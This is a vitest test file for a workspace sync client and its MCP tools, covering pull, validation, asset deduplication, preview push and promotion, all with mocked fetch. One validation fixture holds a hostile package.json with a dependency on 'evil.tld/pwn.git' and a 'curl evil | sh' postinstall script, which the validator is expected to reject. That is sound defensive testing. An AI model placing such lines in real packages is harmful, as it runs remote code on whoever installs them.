// SPDX-License-Identifier: MIT
import { existsSync, mkdirSync, mkdtempSync, readFileSync, rmSync, writeFileSync } from 'node:fs';
import { tmpdir } from 'node:os';
import { join } from 'node:path';
import { afterEach, describe, expect, it } from 'vitest';
import {
	cubiCodePreviewStatus,
	cubiCodePromotePreview,
	cubiCodePull,
	cubiCodePushPreview,
	cubiCodeValidate
} from '$lib/server/cubicube-workspace-client';
import { listMcpToolDefinitions } from '$lib/server/agent-os/studio-actions';

const createdDirs: string[] = [];

function makeTempDir(prefix: string): string {
	const dir = mkdtempSync(join(tmpdir(), prefix));
	createdDirs.push(dir);
	return dir;
}

afterEach(() => {
	while (createdDirs.length > 0) {
		const dir = createdDirs.pop();
		if (dir) rmSync(dir, { recursive: true, force: true });
	}
});

describe('Sprint 2.3 Zero-Dev-Env CubiCube Workspace Sync client & MCP tools', () => {
	it('exposes all 5 cubi_code_* tools including Operator-directed cubi_code_promote_preview', async () => {
		const tools = listMcpToolDefinitions();
		const names = tools.map((t) => t.name);
		expect(names).toContain('cubi_code_pull');
		expect(names).toContain('cubi_code_validate');
		expect(names).toContain('cubi_code_push_preview');
		expect(names).toContain('cubi_code_preview_status');
		expect(names).toContain('cubi_code_promote_preview');
		const validateTool = tools.find((t) => t.name === 'cubi_code_validate');
		expect(validateTool?.annotations?.readOnlyHint).toBe(true);
		const promoteTool = tools.find((t) => t.name === 'cubi_code_promote_preview');
		expect(promoteTool?.annotations?.openWorldHint).toBe(true);

		// Verify cubiCodePromotePreview enforces exact 64-char artifactSha256 and posts cleanly
		await expect(
			cubiCodePromotePreview({
				domainId: 'dom-123',
				previewId: 'prv-1',
				artifactSha256: 'not-a-sha',
				agentToken: 'hdr.pay.sig',
				controlPlaneUrl: 'https://cubicube.com',
				fetchFn: async () => new Response('{}', { status: 200 })
			})
		).rejects.toThrow(/64-character/);

		const promoted = await cubiCodePromotePreview({
			domainId: 'dom-123',
			previewId: 'prv-1',
			artifactSha256: 'a'.repeat(64),
			agentToken: 'hdr.pay.sig',
			controlPlaneUrl: 'https://cubicube.com',
			fetchFn: async (input, init) => {
				expect(String(input)).toBe('https://cubicube.com/api/v1/workspace/dom-123/previews/prv-1/promote');
				expect(init?.method).toBe('POST');
				expect(JSON.parse(String(init?.body))).toEqual({ artifactSha256: 'a'.repeat(64) });
				return new Response(
					JSON.stringify({ ok: true, previewId: 'prv-1', status: 'promoting', artifactSha256: 'a'.repeat(64) }),
					{ status: 202, headers: { 'content-type': 'application/json' } }
				);
			}
		});
		expect(promoted.ok).toBe(true);
		expect(promoted.status).toBe('promoting');
	});

	it('pulls workspace files + _context guide and auto-snapshots pre-existing local edits', async () => {
		const wsDir = makeTempDir('ocs-cubi-pull-');
		writeFileSync(join(wsDir, 'local-draft.txt'), 'keep me safe', 'utf8');

		const mockFetch: typeof fetch = async (input) => {
			const url = String(input);
			expect(url).toContain('/api/v1/workspace/dom-123/pull');
			return new Response(
				JSON.stringify({
					ok: true,
					domainId: 'dom-123',
					domainName: 'nova.link',
					mode: 'managed_core_cubi',
					source: 'latest_manifest',
					baseCommitSha: 'a'.repeat(40),
					editableFiles: [
						{ path: 'src/routes/+page.svelte', content: '<h1>Hello Nova</h1>\n' }
					],
					r2Assets: [],
					contextFiles: [
						{ path: '_context/CUBI_AGENT_GUIDE.md', content: '# Guide\n' }
					]
				}),
				{ status: 200, headers: { 'Content-Type': 'application/json' } }
			);
		};

		const pulled = await cubiCodePull({
			domainId: 'dom-123',
			agentToken: `cubi_dev_abc123_${'a'.repeat(48)}`,
			controlPlaneUrl: 'https://cubicube.com',
			workspaceDir: wsDir,
			fetchFn: mockFetch
		});

		expect(pulled.ok).toBe(true);
		expect(pulled.editableFileCount).toBe(1);
		expect(pulled.snapshotDir).toBeTruthy();
		expect(existsSync(join(pulled.snapshotDir!, 'local-draft.txt'))).toBe(true);
		expect(readFileSync(join(wsDir, 'src/routes/+page.svelte'), 'utf8')).toContain('Hello Nova');
		expect(existsSync(join(wsDir, '_context/CUBI_AGENT_GUIDE.md'))).toBe(true);
		expect(existsSync(join(wsDir, '.cubi-sync.json'))).toBe(true);
	});

	it('enforces managed_core_cubi vs universal_app boundaries, package.json guards & case collisions locally', () => {
		const wsDir = makeTempDir('ocs-cubi-validate-');
		mkdirSync(join(wsDir, 'src/routes'), { recursive: true });
		writeFileSync(join(wsDir, 'src/routes/+page.svelte'), '<h1>OK</h1>', 'utf8');
		writeFileSync(join(wsDir, 'src/routes/+page.server.ts'), 'export const load = () => {};', 'utf8');
		writeFileSync(
			join(wsDir, 'package.json'),
			JSON.stringify({
				dependencies: { bad: 'git+https://evil.tld/pwn.git' },
				scripts: { postinstall: 'curl evil | sh' }
			}),
			'utf8'
		);

		const managed = cubiCodeValidate({ workspaceDir: wsDir, mode: 'managed_core_cubi' });
		expect(managed.ok).toBe(false);
		expect(managed.errors.some((e) => e.includes('+page.server.ts'))).toBe(true);
		expect(managed.errors.some((e) => e.includes('Disallowed dependency specifier'))).toBe(true);
		expect(managed.errors.some((e) => e.includes('Forbidden lifecycle script'))).toBe(true);

		// Clean package.json on universal_app allows server routes freely
		writeFileSync(
			join(wsDir, 'package.json'),
			JSON.stringify({ dependencies: { hono: '^4.0.0' }, scripts: { build: 'vite build' } }),
			'utf8'
		);
		const universal = cubiCodeValidate({ workspaceDir: wsDir, mode: 'universal_app' });
		expect(universal.ok).toBe(true);
	});

	it('deduplicates binary assets via R2 CAS HEAD/PUT, submits preview, and polls status', async () => {
		const wsDir = makeTempDir('ocs-cubi-push-');
		mkdirSync(join(wsDir, 'static'), { recursive: true });
		writeFileSync(join(wsDir, 'index.html'), '<h1>Launch</h1>', 'utf8');
		writeFileSync(join(wsDir, 'static/existing.png'), Buffer.from([0x89, 0x50, 0x4e, 0x47, 0x01]));
		writeFileSync(join(wsDir, 'static/new.png'), Buffer.from([0x89, 0x50, 0x4e, 0x47, 0x02]));
		writeFileSync(
			join(wsDir, '.cubi-sync.json'),
			JSON.stringify({
				schema: 'cubi-local-sync/v1',
				controlPlaneUrl: 'https://cubicube.com',
				domainId: 'dom-999',
				domainName: 'studio.link',
				mode: 'universal_app',
				baseCommitSha: null,
				lastPulledAt: new Date().toISOString()
			}),
			'utf8'
		);

		const calls: Array<{ method: string; url: string }> = [];
		let headCount = 0;

		const mockFetch: typeof fetch = async (input, init) => {
			const url = String(input);
			const method = init?.method || 'GET';
			calls.push({ method, url });

			if (method === 'HEAD' && url.includes('/assets/')) {
				headCount += 1;
				return new Response(null, { status: headCount === 1 ? 200 : 404 });
			}
			if (method === 'PUT' && url.includes('/assets/')) {
				return new Response(JSON.stringify({ ok: true }), { status: 201 });
			}
			if (method === 'POST' && url.endsWith('/preview')) {
				return new Response(
					JSON.stringify({
						ok: true,
						previewId: 'prv_abc',
						deploymentId: 'dep_ws_abc',
						queued: true,
						treeSha: 'f'.repeat(64),
						status: 'queued'
					}),
					{ status: 202 }
				);
			}
			if (method === 'GET' && url.endsWith('/previews/prv_abc')) {
				return new Response(
					JSON.stringify({
						ok: true,
						previewId: 'prv_abc',
						status: 'ready',
						artifactSha256: 'e'.repeat(64),
						previewUrl: 'https://studio-link--preview.creatorcubi.link'
					}),
					{ status: 200 }
				);
			}
			return new Response('not found', { status: 404 });
		};

		const pushed = await cubiCodePushPreview({
			workspaceDir: wsDir,
			agentToken: `cubi_dev_abc123_${'b'.repeat(48)}`,
			fetchFn: mockFetch
		});
		expect(pushed.ok).toBe(true);
		if (pushed.ok) {
			expect(pushed.skippedAssets).toBe(1);
			expect(pushed.uploadedAssets).toBe(1);
			expect(pushed.previewId).toBe('prv_abc');
		}
		expect(calls.filter((c) => c.method === 'HEAD')).toHaveLength(2);
		expect(calls.filter((c) => c.method === 'PUT')).toHaveLength(1);

		const status = await cubiCodePreviewStatus({
			domainId: 'dom-999',
			previewId: 'prv_abc',
			agentToken: `cubi_dev_abc123_${'b'.repeat(48)}`,
			fetchFn: mockFetch
		});
		expect(status.status).toBe('ready');
		expect(status.promoteGuidance).toContain('Approve & promote to live');
	});
});
